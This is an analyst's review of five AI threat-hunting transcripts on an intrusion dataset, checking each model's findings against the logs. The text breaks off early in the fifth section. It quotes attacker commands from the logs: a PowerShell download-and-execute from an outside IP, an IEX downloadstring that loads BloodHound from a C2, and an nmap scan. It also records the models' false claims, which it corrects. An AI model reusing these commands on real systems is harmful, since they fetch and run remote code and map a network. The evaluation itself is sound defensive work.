# Hunter behaviour review — what five cold-start transcripts actually did

2026-12-03. Reader: senior threat hunter. Subject: five `hunt_v2.py` runs on the AINC7
estate, read in full, turn by turn, against the underlying DuckDB.

| # | transcript | model | window | queries | wall |
|---|---|---|---|---|---|
| 1 | `v2_inkling_attack.md` | Inkling-2-Mini-oQ4e-mtp | 2024-11-05 +1d | 44 | 406 s |
| 2 | `v2_inkling_normal.md` | Inkling-2-Mini-oQ4e-mtp | 2024-11-01 +1d | 45 | 398 s |
| 3 | `v2_raon_attack.md` | Raon-1-mini-mlx | 2024-11-05 +1d | 38 | 277 s |
| 4 | `v2_flint_attack.md` | flint-v1.1-MLX-4bit | 2024-11-05 +1d | 45 | 1037 s |
| 5 | `qwen_normal.md` | Qwen3.8-27B-oQ4e-mtp | 2024-11-01 +1d | 45 | 1325 s |

Every transcript is in `/Users/chris/projects/portal-5/coding_task/scratch/coldhunt/`. My data
checks ran read-only against `ainc7_2024-11-05_1.duckdb` and `ainc7_2024-11-01_1.duckdb`
(`duckdb.connect(..., read_only=True, enable_external_access=false)`); the SQL is quoted where a
claim rests on it, so the orchestrator can re-run it. "Turn N" means the transcript's
`## turn N`, which is also query N (one `sql` call per turn except where noted).

Two harness facts matter for reading all five, and are not the models' fault:

- `hunt_v2.py` line 20 truncates **each cell to 500 characters** (`str(v)[:500]`) and the whole
  result to 6000 characters. A long command line therefore arrives cut in the middle, with no
  marker where the cut was. Two of the five runs then called the record truncated.
- There is one flat `events(t, host, source, raw)` table. No process tree, no session id, no
  asset inventory, no IP↔host map. Every relationship a hunter needs (parent→child, host→IP,
  user→host) has to be reconstructed with `raw LIKE` and `json_extract_string`. That is the
  "record" limitation the conclusions come back to.

---

## 1. `v2_inkling_attack.md` — the one that got the middle of the case and missed both ends

This is the strongest run of the five, and it is the one that shows the ceiling: a coherent,
readable, largely correct account of 08:50–10:08 on one host, with the first and last thirds of
the intrusion absent, and three assertions presented as fact that the data contradicts.

### 1.1 The turns that mattered

**Turn 0–3 — learned the estate properly.** Source census, host×source census, then the same
census restricted to the window (turn 3). This is the right opening and it is cheap: four queries,
14 seconds, and it knows there are 2.9M events, 33 hosts, Security and Sysmon as the heavy
Windows sources, three Linux servers (`ns`, `monitor`, `fw1`) and a mail pair. A good hunter does
exactly this.

**Turn 4 — saw the volume jump and dropped it.** `select t::date, count(*) ... group by 1` returns
117k, 329k, …, 451k (Nov 4), **681k (Nov 5)** against a ~340k baseline. The window's volume doubles
and the previous day is already 30% up. It never decomposed that. One `group by t::date, source`
answers it: `/var/log/auth.log` runs 188–208 lines on every prior day and **1158 on Nov 5** (6×),
`audit.log` 2252→3981. The SSH brute force it eventually found at turn 11 was visible at turn 5 as
a volume anomaly, and the Nov 4 rise (before the window) was never asked about at all. This is the
clearest "I had the signal and spent eight queries to find it another way" in the run.

**Turn 6–9 — chose the weakest signal in the estate.** Event-id census (turn 6) is good practice;
the pivot is not. Of 30,434 `4688` process creations, 12,761 `4648`, 2,573 `4776` and **10** `4625`,
it selected `4625` (turn 7) and spent three queries on ten failed logons, then followed one IP out.
It got lucky: the `4625` row it chased (`anonymous`, from 192.168.4.12) happened to be on the
attacker's host. A hunter looking at the same census would have gone to `4688` with
`NewProcessName` outside `System32`, or to logon type 3 from addresses that never appear in the
history — and would have hit `C:\Temp\wupdate.exe` on the first or second query instead of the
fifteenth.

**Turn 10–14 — the pivot that worked.** `raw LIKE '%192.168.4.12%'` across the whole estate (turn
10), then the `auth.log` rows (11–12), then per-source min/max (13), then the Sysmon rows on
`media` (14). Turn 14 is where the run turns: the first row is a DNS query by
**`Image: C:\Temp\wupdate.exe`**. From a username list in `auth.log` it has arrived at the dropped
binary. That is real hunting.

**Turn 15–20 — reconstructed the execution chain, precisely.** `raw LIKE '%wupdate%'` (15), the
08:50:38–08:50:41 Sysmon slice (16–17), and finally the four-row process table (20) that reads:

```
08:50:39.411 cmd.exe  <- WmiPrvSE.exe   MEDIA\servicetech  High
  cmd.exe /Q /c powershell Invoke-Command -ScriptBlock {Invoke-WebRequest
  http://25.18.17.86:81/update_2.exe -OutFile C:\Temp\wupdate.exe;...}
  1> \\127.0.0.1\ADMIN$\__1730796639.0537126 2>&1
08:50:39.438 powershell.exe <- cmd.exe  ... same command
08:50:39.838 event 11: C:\Temp\wupdate.exe written by powershell.exe
08:50:39.860 C:\Temp\wupdate.exe <- powershell.exe  "C:\Temp\wupdate.exe"
```

This is the best single query in any of the five transcripts. It has parent, user, integrity
level, the URL, the redirect target and the write — the whole first stage in one answer. And the
model did **not** read what it had: see 1.2(a).

**Turn 29–30 — the second stage, half-seen.** Same IP substring on `media` 09:00–10:30 returns
the 10:07 `powershell.exe` connections (LDAP 389, `25.18.17.86:4447`, 445 to ~25 hosts) and a
process row with `cmd.exe /c "echo. | powershell get-host"` under `svchost.exe` as
**`NT AUTHORITY\SYSTEM`**, plus a 561-character `-EncodedCommand`. It reads this as "svchost
spawns … as SYSTEM" and moves on. In fact the 08:50 shell was `MEDIA\servicetech`, High integrity;
by 10:07:14 something is running as SYSTEM through a service — that is a privilege escalation
step, and the model neither names it nor asks how it happened.

**Turn 33–35 — gave up on the only encoded payload in the case.** `decode_base64(...)` fails with
`Scalar Function with name decode_base64 does not exist! Did you mean "decode"?` — and the model
never tries `decode`, never tries `from_base64`, never fetches the tail of the 561-character field
it just measured (turns 34–35 measure `length(...)` twice). The payload it abandoned is:

```
IEX (new-object net.webclient).downloadstring('http://25.18.17.86:4447/6h7mqd6JQ9SJ7t');
Invoke-BloodHound -OutputDirectory "C:\Windows\TEMP" -ZipFileName ycnchogri
-Staleness -MemCache -c All -InputFormat None
```

(read from the same row with `base64.b64decode(...).decode('utf-16-le')`). That names the tool,
the C2 path and the collection options. The run's report instead says the payload was "truncated
in logs" and lists it under "what was NOT seen". It was neither truncated nor unseen; it was
abandoned after one error message.

### 1.2 Wrong meaning

**(a) "Compromise of media.office.bnhq7.rotso (192.168.4.12) via malicious download."** — report,
CASE 1 title. The 08:50 process tree is not a user downloading something; it is
`WmiPrvSE.exe` → `cmd.exe /Q /c` → redirect to `\\127.0.0.1\ADMIN$\__<epoch>`, which is the
signature of remote WMI execution (`wmiexec`-style). And the logon that carries it is there to be
read: media's Security log has login type 3, **NTLM V2**, target `servicetech`, source
**192.168.2.11** at `08:50:39.113` — 0.3 s before the first `cmd.exe` at `.341`. 192.168.2.11 is
`pv1c2.radio.bnhq7.rotso`, one of the three `pv*c2` radio-playout hosts behind the apache app on
`monitor` (`/messages/pv1c2` etc.). The map is in the record: every
Sysmon event-3 row carries `SourceHostname`+`SourceIp` (built in one query:
192.168.2.11/pv1c2.radio, 192.168.2.12/pv2c2.radio, 192.168.4.20/apps.office,
192.168.4.12/media.office, 192.168.4.5/dc, 192.168.4.15/ns, 192.168.4.22/monitor,
192.168.4.16/mail …). So the start of the case is not the download on media; it is **someone
operating on the playout host pv1c2 who already held `servicetech`'s password**. The model called
the victim's execution the intrusion and never asked who was holding the other end of the WMI call.
My check:

```sql
select t, json_extract_string(raw,'$.data.LogonType') lt,
       json_extract_string(raw,'$.data.IpAddress') ip,
       json_extract_string(raw,'$.data.TargetUserName') tgt
from events where source='Security' and host='media.office.bnhq7.rotso'
 and json_extract_string(raw,'$.event_id')='4624'
group by 1,2,3,4 having ip='192.168.2.11';
-- 192.168.2.11 | 3 | servicetech | 29 rows, 08:50:39.113 .. 09:38:39.739, no other day
```

`servicetech` appears **nowhere** in the normal-day estate (0 rows). A service account's first
appearance is an NTLM network logon from the app server at the exact second of the WMI call.

**(b) "svchost.exe sets registry values InvDB-Ver/InvDB-Pub/InvDB-Path=… — persistence mechanism
tied to the dropped binary."** — report, CASE 1 bullet 2, from turns 16–17. Those are Sysmon's
**own** file-inventory writes: `TargetObject` is `\REGISTRY\A\{bab4a70e-…}` and the `RuleName` is
literally `InvDB-Path` / `InvDB-Ver` / `InvDB-CompileTimeClaim` — the Sysmon rule names, printed in
the rows the model quoted. It read the logging agent's bookkeeping as attacker persistence, and
put it in the report as a finding with a recommended hunt ("hunt for other hosts with InvDB-Path
registry values"). That hunt returns every Windows host with Sysmon.

**(c) "DC logs MEDIA$ logons from 192.168.4.12 every ~5 min (4624), plus 4768/4769 … not an
external source."** — report, CASE 1 bullet 6, from turn 38. This is baseline machine-account
traffic that is *lower* on the attack day than every prior day:

```sql
select t::date d, count(*) from events
where source='Security' and host='dc.office.bnhq7.rotso'
  and json_extract_string(raw,'$.event_id')='4624'
  and json_extract_string(raw,'$.data.TargetUserName')='MEDIA$'
  and json_extract_string(raw,'$.data.IpAddress')='192.168.4.12'
group by 1 order by 1;
-- Oct29 99, Oct30 231, Oct31 227, Nov1 230, Nov2 232, Nov3 234, Nov4 220, Nov5 144
```

It is listed inside the attack narrative. A reader takes it as attack evidence; it is the
quietest day of the week.

**(d) "nothing after the C2 connection at 10:07-10:08"; "Nothing outside the media.office chain
stood out as independent anomalous activity."** — report, "What was NOT seen" and "What I examined
and dismissed". From 10:19 to 14:29 the same host runs the operator's hands-on-keyboard phase, all
of it in `Microsoft-Windows-Sysmon/Operational` event 1 on `media`:

```
10:19:43 notepad.exe            <- svchost.exe          SYSTEM
10:36:20 C:\Temp\update_2.exe   <- notepad.exe          SYSTEM
10:47:42 notepad.exe            <- C:\Temp\update_2.exe SYSTEM
11:20:35 powershell Expand-Archive ...\nmap-7.70.zip -> c:\temp\
11:26:08 powershell Expand-Archive ...\nmap-7.70.zip -> c:\vmtools\
11:41:57 nmap.exe -v -T0 -Pn -p61616 -f 192.168.4.5 -oX ...\nmap_remote_iface_70411_custom.xml
11:41 / 11:47 net.exe, net1.exe (×5)
12:19:11..12:26:23 512 × PING.EXE -n 1, 256 addresses in 192.168.3.0/24 + 256 in 192.168.4.0/24,
                   every one a child of notepad.exe
13:06:44 C:\Temp\l_test.exe, reg.exe ×3, appcmd.exe, cmd.exe ×3   <- notepad/implant
13:59:42 192.168.4.22:5000, 192.168.4.12:4448
```

`notepad.exe` never appears on media on any other day (2 rows, both Nov 5). It spawns 512 pings,
the nmap installers, `net.exe`, `l_test.exe` and the SSH attempts the model *did* find
(`notepad` → 192.168.4.15:22 ×129, .22:22 ×86, .1:22 ×64). The model found the SSH noise by
following the IP, but never asked **what process was making those connections** — one
`select Image, ParentImage from ... where event_id='1'` on the victim would have produced the
implant, the two-subnet sweep, the nmap upload and the scan of the DC on 61616. Its own report
then states "nothing after 10:08", which is the opposite of the record.

**(e) "the decoded EncodedCommand payload (truncated in logs)"** — report, "What was NOT seen".
Neither: the field is complete (561 chars) and decodes (1.1, turn 33–35). The truncation was
`hunt_v2.py`'s 500-character cell cut; the model saw the cut, measured the length twice, and
attributed the gap to the record.

**(f) "plus 4768/4769 Kerberos ticket requests … at 12:18:51 and 13:34:11"** inside the case. Same
problem as (c): Kerberos TGT/TGS for a machine account recur constantly on this DC (617 + 1137
rows for the day, turn 7). Two of them inside the window are not evidence of anything.

What it got right, and should be said plainly: the download→write→execute sequence with correct
times; the LDAP SRV discovery at 09:33 by `wupdate.exe`; the 445 fan-out from a SYSTEM powershell
to ~25 hosts; the link from that fan-out to `MEDIA$` 4624s on the targets; the SSH brute force and
its usernames; the fact that all internal traffic originates from media (Sysmon `SourceIp`
192.168.4.12) and 25.18.17.86 is the only external address; and that the SSH attempts failed (my
check agrees — no `Accepted` from 192.168.4.12 in any `auth.log` row).

### 1.3 What it never asked

Each of these is a question a person would have been bothered by at that moment, and a query that
would have answered it.

1. **"Who is 192.168.2.11, and why is it authenticating as `servicetech` 0.3 s before the WMI
   child?"** It had the IP-adjacent rows at turn 38 and never asked what host it was. The answer
   (`pv1c2.radio`) is the actual entry point, and it is one `select distinct SourceIp,
   SourceHostname … where event_id=3` away.
2. **"What has this host been *running*?"** After turn 20 it never queries event 1 on media again.
   The victim's process table is the highest-yield table in the estate and it is 512 rows of
   obvious intrusion.
3. **"What is on the other end of the SSH connections?"** `notepad.exe`. Same query as (2).
4. **"Did the encoded string decode?"** One `from_base64` away from the tool name and C2 path.
5. **"Has this host ever made a 445 or 22 connection before?"** It asserts "mass SMB lateral
   movement" without a baseline. On the normal day `media` has **zero** Sysmon event-3 rows, so
   the honest answer is "I have nothing to compare against" — which is a gap worth stating, and
   the model never tried, so it could not state it. (Checked: 0 rows for media event 3 on Nov 1.)
6. **"What is the hash of `wupdate.exe`, and does it appear anywhere else?"** The `Hashes` field
   is in the raw it quoted at turn 16 (`MD5=7353F60B…`). One query. It recommended the hunt in the
   report instead of running it. (Answer: `wupdate` and `update_2.exe` appear only on media; the
   C2 address appears only on media — I checked, ~1 query each.)
7. **"Why does a Windows wordlist hit Linux sshd?"** The usernames in the `auth.log` rows it read
   at turn 12 are Windows account names — `wdagutilityaccount`, `umfd-0`, `umfd-1`, `dwm-1`,
   `defaultaccount`, `local service`, `network service`. That is a tool artefact with real
   meaning (the actor's toolchain is Windows-native, consistent with nmap and the implant on
   media) and it is in the rows in front of it. It read four of them and remarked on none.
8. **"Which source did I dismiss without reading?"** Its closing section claims it examined and
   dismissed `bird.log`, `syslog`, `apache access/error`. It never read a single row of apache
   access (147,021 rows), syslog (448,502) or `bird.log`; it only read rows that matched the IP.
   A person signing that report would have to either read them or say "not looked at".

### 1.4 The report

**Would I act on it?** Yes, and fast — but the containment would be wrong in two places that
matter. I would isolate `media` on the strength of turn 20 alone, which is correct. I would not
know that `pv1c2` is where the operator is standing, so I would leave the actual beachhead running;
and I would not know the host has a SYSTEM implant masquerading as `notepad.exe` with a
`C:\Temp\update_2.exe` loader, so I would "reimage media" and the persistence story would be gone
with it. The action list ("isolate media, block 25.18.17.86") is right for the evidence it has and
under-scoped for the evidence in the record.

**Certainty.** The narrative 08:50–10:08 is stated at the right confidence and is right. Three
claims are stated as fact and are not: the registry "persistence" (b), the DC machine-account
logons as case evidence (c), and completeness ("nothing after 10:08", "nothing outside this
chain") (d). The last is the dangerous one, because it is the sentence a duty analyst uses to stop
looking.

**What's missing to act.** The origin host and account (pv1c2, `servicetech`); the escalation step
(servicetech High → SYSTEM by 10:07); the persistence (notepad/update_2 relay); the tooling
(nmap, BloodHound, ping sweep); and an honest list of what was not read. All five are in the
record it already queried.

---

## 2. `v2_inkling_normal.md` — the same model on a quiet day: right answer, two leads, one false one

Same model, four days of history, no intrusion. It reaches the correct bottom line ("No fully
confirmed intrusion") and offers two leads with innocent readings. One lead is real work; the other
is an artefact of never looking backwards. The run also loses a fifth of its budget to one DuckDB
behaviour, which is our tool's fault, not the model's.

### 2.1 The turns that mattered

**Turn 0 — two censuses, and the only mapping opportunity it got.** `source` then `host`, 33 hosts.
One is `unknown_agent` (256 rows), never asked about. More usefully, turn 7 prints a Sysmon event-3
row for `apps.office`:

```
"SourceHostname": "pv2c2.radio.bnhq7.rotso", "SourceIp": "192.168.2.12",
"DestinationHostname": "apps.office.bnhq7.rotso"
```

The record **contains an IP↔host map** in event 3 (`SourceIp` + `SourceHostname`), for free, on
every connection. Neither this run nor the attack run ever builds it. One
`select distinct SourceIp, SourceHostname … where event_id=3` gives the estate's address book —
and on the attack day that table is what names `pv1c2.radio` as the host behind 192.168.2.11.

**Turn 14 — the diurnal curve.** Hourly counts for the window (13.7k at 00:00, peaking 20.0k at
07:00, 9.5k at night). This is the right way to learn "normal", it is one query, and it is the only
baseline this run actually builds. It never applies it to anything it flags.

**Turn 16–21 — found the only POST, then over-read it.** Path census (17) shows a single
`POST /send/pv1c2` against 23,290 GETs; turns 18–21 spend four queries reading ~90 near-identical
polling rows one page at a time. This is where a hunter asks the only question that matters about a
one-off: *how often does this happen on other days?* Three days of history are in the same table.
The answer (my check, `raw like '%POST%' group by t::date`):

```
2024-10-29  12
2024-10-30 157
2024-11-01   1
```

One POST is a **quiet** day. Two days earlier there were 157. The lead it ranked second-strongest
is a baseline artefact, and the query to kill it is one line.

**Turn 38 — process census on the whole estate.** Top-30 images for event 1, then (39) `nslookup`
and (40) `cmd.exe` details. It correctly clears `nslookup` (Exchange health worker) and
`WaaSMedic` (Windows update), and lands on the two `PSEXESVC.exe`-parent `cmd.exe` rows. Good
instinct: rank, then explain the top of the list.

**Turn 40–44 — the real lead, and honest persistence.** It gets `cmd.exe` parented by
`C:\Windows\PSEXESVC.exe` on `hq02` (09:15:57, `tovand`) and `hq12` (10:36:31, `boahl`), plus
`explorer.exe`→`cmd.exe` under `localadministrator` (hq20) and `domainadministrator` (apps). Its
innocent explanation is right — this estate runs PsExec all week (my check: `psexesvc` strings on
hq20 from Oct 29, 100 rows, and on a dozen other hq hosts), and the named users are ordinary admins.
Its proposed discriminator (4624/4672 source workstation for tovand/boahl at those times) is what I
would do next.

### 2.2 Wrong meaning

**(a) CASE 2, "single POST … only ONE POST exists all day", ranked second-strongest.** The POST is
not anomalous; the day is unusually quiet. The run never asked the question its own evidence
demands. Same failure as the attack run's DC machine-account logons: rare *in the window*, when the
history needed to judge it is in the table.

**(b) "I could not pull the full CommandLine … (raw was truncated in display)…"** — report, CASE 1.
The value is `"cmd"`. Turn 44 fetched the tail with `substr(raw, length(raw)-800)` and printed
`"CommandLine": "\"cmd\" "` — complete. The gap it declared had been closed one turn earlier. The
500-character cell cut hid the *field*, not the *value*, and it never distinguished the two.

**(c) "PowerShell Operational: 2 events … benign."** — report, CASE 3. Two events is one query to
read. A source with two rows in a day is either nothing or everything; dismissing it unread is a
guess dressed as a dismissal.

**(d) "named users seen: lax, urbgro, benlju, annlun … (all typical logon noise)."** True as far as
it goes, but these are the same named users who log on to `media` from 192.168.3.x all day (my
attack-day check: 21 workstation users, 50–130 type-3 logons each to media). That pattern is the
cover the intrusion used. Calling it noise without asking *why workstations authenticate to a media
server* is the normal-day twin of the attack-day blindness.

### 2.3 What it never asked

1. **"Is one POST a day normal here?"** — the lead it ranked second dies to one query.
2. **"What is the address book?"** — event 3 carries `SourceIp`+`SourceHostname`; never aggregated.
   This gap alone explains most of section 1's origin failure.
3. **"What are `localadministrator`, `domainadministrator`, `Operator-PV1..3` for?"** Four
   privileged identities in the rows it read (turns 40–41); it never asked which an attacker wants,
   or where they log on.
4. **"What is the app on `monitor`?"** 23k requests/day to `/messages/pvXc2` from 192.168.3.x; it
   never asked what the application is or who the three pollers are. The business tells you which
   event matters.
5. **"What is `unknown_agent`?"** In the host census it printed (turn 0), never asked.

### 2.4 The report

**Would I act?** No — the right call. "No fully confirmed intrusion", two leads with innocent
readings, a named discriminator for each. Usable: I would ask for the tovand/boahl logon source and
move on.

**Certainty.** Well-calibrated at the bottom line, careful to say "bounded by those gaps". Two
declared gaps do not exist (b); one high lead is not a lead (a). The failure is not over-claiming an
intrusion — it is spending four queries on an artefact while never building the address book that
would have made the next day's run decisive.

**A note on the tool, not the model.** Turns 22–30 (nine model turns, five of them errors) are one
DuckDB behaviour:

```
ERROR InvalidInputException: Malformed JSON at byte 7 of input: unexpected content after document.
Input: "192.168.3.22 - - [01/Nov/2024:08:46:10 +0100] "..."
```

`json_extract_string(raw, …)` in a projection is evaluated over rows from *other* sources even when
`WHERE` says `source='Security'`; the subquery at turn 28 does not help; `regexp_extract` does (I
re-ran both forms — EVIDENCE). The system prompt's guide says `json_extract_string(raw,'$.a.b')`
works. It does not, on a mixed table, without a guard. That sentence cost this run ~20% of its
budget. Either fix the guide or give the table a `json` column so the extract cannot see a syslog
line.

---

## 3. `v2_raon_attack.md` — the run that read the intrusion and called it a job

38 queries, 277 s, the same attack day as section 1. It reports the SSH brute force and the BIRD
log, and it files the intrusion under "ordinary activity":

> "Windows PowerShell scripts on media.office run by MEDIA\servicetech writing temp files (benign
> scripted job)." — report, "Also noted as ordinary activity"

That sentence is the whole case. This is the run the operator's evidence refers to when a model
"read the malicious download and dismissed it as a benign scripted job" — and the rows it was
looking at are not ambiguous: they are the same rows section 1 reconstructed at its turn 20.

### 3.1 The turns that mattered

**Turn 0–8 — census, then the address book, printed and dropped.** Counts, sources, hosts, event-id
census for Security and Sysmon (turns 4–5), then two Sysmon event-3 rows (turn 8) whose
`SourceHostname`/`SourceIp` pair is the estate's IP map:

```
"SourceHostname": "pv1c2.radio.bnhq7.rotso", "SourceIp": "192.168.2.11",
"DestinationHostname": "apps.office.bnhq7.rotso"
```

It prints the address of the attacker's host at query 8 and never uses it. At turn 36 the same run
says "no definitive SourceIp/DestinationIp mapping confirmed" — while holding the row.

**Turn 22 — found the intrusion.** `raw LIKE '%powershell%'` in the window returns the 08:50:39
chain: `WmiPrvSE.exe` → `cmd.exe` `MEDIA\servicetech` → `powershell`, plus event 11 writing
`C:\Temp\wupdate.exe`. Five rows, one query, the exact evidence. It reads "benign scripted job" and
moves to the BIRD log for eight queries (25–28).

**Turn 35–37 — found the brute force one minute at a time.** `raw LIKE '%Failed%'` (35) returns the
13:17:20 burst on `ns`; the 13:17 minute (37) returns 40 rows of `Invalid user` / `pam_unix`
failures from 192.168.4.12. It notices "username enumeration including job-role name servicetech" —
the same account it had just called benign — and does not make the link. It also does not notice the
source ports (`50599, 50600, 50601 … 50620`), which say one scripted loop, not a person.

**Turn 36 — had the target side and did not read it.** `raw LIKE '%192.168.4.12%' group by source,
host` returns 349 Sysmon rows on `media` and ~50–76 on each hq host. That is the intrusion's own
footprint, counted. The run never selects a single one of those rows.

### 3.2 Wrong meaning

**(a) "benign scripted job."** The rows say `ParentImage: WmiPrvSE.exe`, `cmd.exe /Q /c`, a
redirect to `\\127.0.0.1\ADMIN$`, an `Invoke-WebRequest` to a public address on port 81, and a
binary written to `C:\Temp` then executed. Whatever a model knows about "scripted jobs", none of
them look like this, and two of the four rows say so explicitly. This is a **meaning** failure, not
a coverage failure: it had the evidence.

**(b) "Sysmon network flows entirely internal (192.168.* only)."** False. The media rows contain
`2024-11-05 10:07:17.129 … Image powershell.exe, DestinationIp 25.18.17.86, DestinationPort 4447`.
The conclusion was drawn from two queries (29, 34) that filter `SourceIp NOT LIKE '192.168.%'` —
the wrong column. The C2 connection has a private *source* and a public *destination*; a hunter
looking for egress filters `DestinationIp`. Two queries, both semantically wrong, produced a
negative that the report states as a finding.

**(c) "an authorized test box on that address … no such host can be identified in the raw events."**
— report, PRIMARY CASE. The host is identified at turn 8 and again at turn 33
(192.168.2.11/12/13 → 192.168.4.20:61613). The statement is not a gap in the record; it is a gap in
the reading.

**(d) BIRD log as a "secondary observation".** 870 of the same line inside the window, identical on
every prior day (it checked Oct 29 at turns 11 and 26). It still puts "possible hijack of default
route" on the board next to a real intrusion. Not wrong to mention; wrong to rank above the
process tree it already had.

### 3.3 What it never asked

1. **"Why is `servicetech` both the user of the PowerShell that wrote `wupdate.exe` and a username
   in the SSH list?"** The connection is in two of its own result sets (turns 22 and 35) and it
   draws neither.
2. **"What is on 192.168.4.12?"** Turn 36 counts 349 media rows; the answer is in the first of
   them. This is the same question section 1 failed, and the same one-query answer.
3. **"Which column holds the destination?"** Both egress queries filter the source.
4. **"What did the hq hosts log about this address?"** 50–76 rows per host (turn 36) — unread.
5. **"Why does the SSH wordlist use Windows account names?"** It lists them (`umfd-0`, `dwm-1`,
   `wdagutilityaccount`, `defaultaccount`) and asks nothing.

### 3.4 The report

**Would I act?** Partly. The SSH case is real and correctly described; I would block 192.168.4.12
and go looking for the host. But nothing in the report says the estate is compromised, and the one
sentence that matters ("benign scripted job") would let a reader close the ticket. The BIRD log
would consume the first hour of an analyst's attention.

**Certainty.** Wrong in the dangerous direction on the central event (a), and wrong on a factual
claim about the data (b). The SSH case is stated at about the right confidence, but from one minute
of a ninety-minute campaign.

**Tool cost.** Nine of 38 queries (24%) were spent on dialect traps, and each is reproducible:
`json_extract_string` in a projection over the mixed table (turns 13, 15, 18, 34); backslash-escaped
quotes inside a single-quoted literal, which returns 0 rows rather than an error (turns 20, 29, 30 —
it caught and fixed this itself at 31); a column that does not exist (`computer`, turn 23); and
`LIKE '%-enc%'` against `-EncodedCommand`, which is case-sensitive (turn 24). A run with 24% of its
budget on syntax has 29 queries for a 2.9M-row estate; section 1 had 44. The comparison between these
two runs is as much about that 15-query difference as about the models.

---

## 4. `v2_flint_attack.md` — the run with the best method and the worst reading

45 queries, 1037 s, one cut-off reply. This is the only run that used the history to prove an
indicator was new, and it produced the correct primary case because of it. It then misread the
second stage's tool name and declared the case closed. If I could keep one behaviour from all five
runs, it is this run's baseline of the indicator; if I could fix one, it is this run's decoding.

### 4.1 The turns that mattered

**Turn 6 — found the download in plaintext and knew what it was.** Selecting the small sources
returns the `Windows PowerShell` event 600 rows with
`HostApplication=powershell Invoke-Command -ScriptBlock {Invoke-WebRequest http://25.18.17.86:81/update_2.exe -OutFile C:\\Temp\\wupdate.exe;C:\\Temp\\wupdate.exe}`.
Six rows, complete command, host, time. This is the intrusion's first stage, in the clear, at query
6 of 45.

**Turn 14 — a hallucinated query.** One `SELECT` with 47 `count(*) FILTER` columns over
`raw ILIKE '%% 25.18.17.86%'` — a `%%` pattern that can never match — returns a row of zeros from a
subquery that already filtered on the same impossible string. It cost one query and one read; the
same information arrived properly at turn 26.

**Turn 26 / 32 / 39 — the best move in any of the five runs.** It counted the indicator in the
window and in the history separately: `%25.18.17.86%` = 12 rows, all on Nov 5 (turn 26); `t <
Nov 5` = **0** (turn 32); whole window = 12 (turn 39); `%wupdate%` = 76, history 0. That is the
question a hunter asks and the reason this run's Case 1 is stated with justified confidence:
"`25.18.17.86` and `wupdate` appear 0 times in the history". No other run did this for the
indicator it found. (Section 1's MEDIA$ claim, section 2's POST claim and section 3's "benign job"
would all have died on the same query.)

**Turn 40 — touched the second stage and misread it.** `raw ILIKE '%psexec%'` returns two event-11
rows on media at 11:20:41 and 11:26:15, both under `C:\vmtools\…`. The match is the file
`nselib\data\psexec\nmap_service.vcproj` — a source file inside the **Nmap 7.70 distribution**. The
report renders the path as `C:\vmtools\map-7.70\...` and the artefact as "psexe-related target",
"psexe content". The record says `nmap-7.70` and `nmap_service.vcproj`. The mechanism is almost
certainly the path's backslash: `\nmap-7.70` read as a newline plus `map-7.70`, and
`psexec\nmap_service` read as `psexec`. Whatever the cause, the second-stage tool was never
identified as Nmap, and the event-1 rows that show it running were never read:

```
11:41:57 C:\Temp\nmap-7.70\nmap.exe  <- notepad.exe
  nmap.exe -v -T0 -Pn -p61616 -f 192.168.4.5 -oX ...\nmap_remote_iface_70411_custom.xml
```

**Turn 45 — the report.** Two cases, both on `media`, the first correct and well-argued, the second
real but mislabelled. It says "no later 'after' step beyond the two host events" — the run stopped
looking at 11:26.

### 4.2 Wrong meaning

**(a) "psexe-related target … the word 'psexe' do not appear in the history."** — report, Case 2.
The word is in the filename of an Nmap source file, in a `C:\vmtools\nmap-7.70\` tree, at the same
moment a `powershell Expand-Archive -LiteralPath 'c:\vmtools\nmap-7.70.zip'` runs. Reading the
distribution's internal file names as the operator's tool is a decoding error with a security
consequence: the report points the analyst at PsExec, not at a port scan of the DC.

**(b) "The repeating `Windows PowerShell` 600/400/403 series … match background patterns."** —
report, "Background / ordinary". It does not. `Microsoft-Windows-PowerShell/Operational` has **83
rows in the window, 10:07:15–11:26:08, and 3 rows in the entire history** (its own turn 31 count:
`Microsoft-Windows-PowerShell/Operational | 3 | 3 | 2024-10-29 14:50 … 2024-11-03 12:50`). A source
that exists only during the intrusion is the definition of not-background. The run had the number
and wrote the sentence anyway.

**(c) Case 1 as "PowerShell … downloads and stages".** The row it printed at turn 27 says
`ParentImage: C:\Windows\System32\wbem\WmiPrvSE.exe`, `User: MEDIA\servicetech`. It reports the
download without the remote-execution parent or the account — the same omission as section 1, and
the one that decides whether media was the entry point or a hop.

**(d) `host = 'media.office.bnhq7'` (turns 42, 43).** A host name that does not exist in the table
(the real value is `media.office.bnhq7.rotso`). Both queries return 0 rows and the run accepts the
empty answer, then re-runs the host census (44) to recover. Two queries lost, and a 0-row answer
read as a finding twice.

### 4.3 What it never asked

1. **"What started the PowerShell at 11:20?"** `notepad.exe` — the implant. The parent is in the
   event-1 row, one query from the case it already had.
2. **"What ran after 11:26?"** 26 process creations at 11:41–11:48 (nmap install and scan), 512
   pings at 12:19, `l_test.exe`/`appcmd.exe` at 13:06. It declares there is nothing after 11:26.
3. **"Who is 192.168.4.12, and what is it doing to `ns`/`monitor`/`fw1`?"** The SSH brute force
   never appears in this report; `auth.log` was sampled once (turn 10, 15 rows of cron).
4. **"Why does the PowerShell source start at 10:07:15 and stop at 11:26:08?"** It had those exact
   min/max values at turn 2 and again at 19.

### 4.4 The report

**Would I act?** Yes on Case 1 — this is the most actionable first case of the five, because the
history baseline makes the novelty claim sound. Case 2 would send me to the wrong tool (PsExec
rather than Nmap) and to the wrong conclusion ("a second set of interactive events" rather than
"the operator staged a scanner and scanned the DC"). The missing second half of the day is the
difference between "contain one host" and "the estate is being enumerated".

**Certainty.** Case 1 is right and well-calibrated; the "what I checked to rule out the innocent
explanation" paragraph is the best-reasoned paragraph in any of the five transcripts. Case 2 is
stated confidently and identifies the wrong artefact. "No later step" is a false negative.

**Tool cost.** ~12 of 45 queries went to SQL that could not run: three `GROUP BY` clauses
containing aggregates (28–30), an invented truncated host literal (42–43), a `%%` pattern (14), a
`...` placeholder pasted into SQL (17, 21), a `2>&1 | head` shell fragment pasted into SQL (21, 34),
and a malformed tool call that produced a `finish length` reply (28). The harness's retry rule
worked — the cut reply was not fed back — but the retry was a broken query. This run also spent
17 minutes of wall clock, most of it in the nine-minute gap between turns 27 and 28.

---

## 5. `qwen_normal.md` — the run that found the baseline and argued against it

45 queries, 1325 s, normal day. This is the most fluent hunter of the five: it reads command
lines, builds a process tree, checks baselines, and distinguishes machine-account noise. It also
ends with **"A confirmed, ongoing compromise"** on a day with no intrusion, and its two cases are
the two most instructive false positives in the set.

### 5.1 The turns that mattered

**Turn 9–12 — straight to the right tables.** Event-id census for both Windows sources, then
